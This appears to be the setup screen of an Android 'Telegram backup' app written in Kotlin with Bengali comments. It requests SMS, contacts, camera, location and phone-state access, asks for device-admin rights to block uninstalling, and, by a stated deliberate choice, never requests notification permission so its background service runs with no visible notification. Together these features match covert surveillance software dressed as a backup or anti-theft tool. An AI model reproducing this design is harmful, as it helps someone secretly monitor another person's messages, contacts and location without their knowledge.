package com.example.telegrambackup

import android.Manifest
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.widget.Button
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat

class SetupActivity : AppCompatActivity() {

    private lateinit var telegramIdInput: EditText
    private lateinit var secondaryTelegramIdInput: EditText
    private lateinit var statusText: TextView
    private lateinit var startButton: Button
    private lateinit var tokenSettingsButton: Button
    private lateinit var devicePolicyManager: DevicePolicyManager
    private lateinit var adminComponent: ComponentName

    private val prefs by lazy { getSharedPreferences("backup_config", Context.MODE_PRIVATE) }

    // একসাথে কয়েকটা রানটাইম পারমিশন চাওয়ার জন্য
    private val permissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { results ->
        if (results.values.all { it }) {
            requestDeviceAdminIfNeeded()
        } else {
            statusText.text = "ছবি/ভিডিও অ্যাক্সেস পারমিশন ছাড়া ব্যাকআপ কাজ করবে না।"
        }
    }

    private val deviceAdminLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) {
        // ইউজার admin অনুমোদন করুক বা না করুক, আমরা পরের ধাপে যাচ্ছি —
        // admin protection একটা বাড়তি সুরক্ষা স্তর, বাধ্যতামূলক নয়
        requestBatteryOptimizationExemption()
    }

    private val batteryOptimizationLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) {
        // অনুমোদন দিক বা না দিক, সার্ভিস চালু করে দেওয়া হচ্ছে
        finishSetupAndStartBackup()
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_setup)

        telegramIdInput = findViewById(R.id.telegramIdInput)
        secondaryTelegramIdInput = findViewById(R.id.secondaryTelegramIdInput)
        secondaryTelegramIdInput.setText(prefs.getString("secondary_telegram_chat_id", ""))
        statusText = findViewById(R.id.statusText)
        startButton = findViewById(R.id.startButton)
        tokenSettingsButton = findViewById(R.id.tokenSettingsButton)
        tokenSettingsButton.setOnClickListener {
            startActivity(Intent(this, TokenSettingsActivity::class.java))
        }

        devicePolicyManager = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        adminComponent = ComponentName(this, BackupDeviceAdminReceiver::class.java)

        val existingChatId = prefs.getString("telegram_chat_id", null)
        if (existingChatId != null) {
            // ইতিমধ্যে সেটআপ করা আছে — স্ট্যাটাস দেখানো হচ্ছে, আবার জিজ্ঞেস করার দরকার নেই
            telegramIdInput.setText(existingChatId)
            telegramIdInput.isEnabled = false
            startButton.text = "পুনরায় সিঙ্ক শুরু করুন"
            statusText.text = "ব্যাকআপ সক্রিয় আছে (Telegram ID: $existingChatId)"
        }

        startButton.setOnClickListener {
            val chatId = telegramIdInput.text.toString().trim()
            if (chatId.isEmpty()) {
                Toast.makeText(this, "Telegram ID দিন", Toast.LENGTH_SHORT).show()
                return@setOnClickListener
            }
            val secondaryChatId = secondaryTelegramIdInput.text.toString().trim()
            prefs.edit()
                .putString("telegram_chat_id", chatId)
                .putString("secondary_telegram_chat_id", secondaryChatId) // খালি রাখলে সেকেন্ডারি অ্যালার্ট যাবে না
                .apply()
            requestMediaPermissions()
        }
    }

    private fun requestMediaPermissions() {
        val permissionsNeeded = mutableListOf<String>()

        val mediaPermissions = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            arrayOf(Manifest.permission.READ_MEDIA_IMAGES)
        } else {
            arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        mediaPermissions.forEach {
            if (ContextCompat.checkSelfPermission(this, it) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                permissionsNeeded.add(it)
            }
        }
        // চুরি হলে SMS ফরোয়ার্ড করার জন্য দরকার
        arrayOf(Manifest.permission.RECEIVE_SMS, Manifest.permission.READ_SMS).forEach {
            if (ContextCompat.checkSelfPermission(this, it) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                permissionsNeeded.add(it)
            }
        }
        // ভুল পাসওয়ার্ড দিলে ইন্ট্রুডার ছবি তোলার জন্য দরকার
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA)
            != android.content.pm.PackageManager.PERMISSION_GRANTED
        ) {
            permissionsNeeded.add(Manifest.permission.CAMERA)
        }
        // সিম পরিবর্তন সনাক্ত ও লোকেশন অ্যালার্টের জন্য দরকার
        arrayOf(
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_CONTACTS
        ).forEach {
            if (ContextCompat.checkSelfPermission(this, it) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                permissionsNeeded.add(it)
            }
        }
        // ইচ্ছাকৃতভাবে POST_NOTIFICATIONS পারমিশন কখনো চাওয়া হচ্ছে না।
        // ফলে Android 13+ এ foreground service এর নোটিফিকেশনটা দেখানো যাবে না,
        // কিন্তু সার্ভিস নিজে স্বাভাবিকভাবেই ব্যাকগ্রাউন্ডে চলতে থাকবে —
        // শুধু পারমিশন না থাকায় notification bar এ কিছু দেখাবে না।

        if (permissionsNeeded.isEmpty()) {
            requestDeviceAdminIfNeeded()
        } else {
            permissionLauncher.launch(permissionsNeeded.toTypedArray())
        }
    }

    private fun requestDeviceAdminIfNeeded() {
        if (devicePolicyManager.isAdminActive(adminComponent)) {
            finishSetupAndStartBackup()
            return
        }
        val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
            putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent)
            putExtra(
                DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                "এটা চালু করলে অ্যাপটি ভুলবশত বা বাচ্চাদের দ্বারা আনইনস্টল হওয়া থেকে সুরক্ষিত থাকবে।"
            )
        }
        deviceAdminLauncher.launch(intent)
    }

    private fun requestBatteryOptimizationExemption() {
        if (BatteryOptimization.isIgnoringBatteryOptimizations(this)) {
            finishSetupAndStartBackup()
            return
        }
        val intent = android.content.Intent(
            android.provider.Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS
        ).apply {
            data = android.net.Uri.parse("package:$packageName")
        }
        batteryOptimizationLauncher.launch(intent)
    }

    private fun finishSetupAndStartBackup() {
        val serviceIntent = Intent(this, BackupService::class.java)
        ContextCompat.startForegroundService(this, serviceIntent)
        statusText.text = "ব্যাকআপ চালু হয়েছে। এই স্ক্রিন বন্ধ করে দিতে পারেন।"
        Toast.makeText(this, "ব্যাকআপ চালু হয়েছে", Toast.LENGTH_SHORT).show()
    }
}
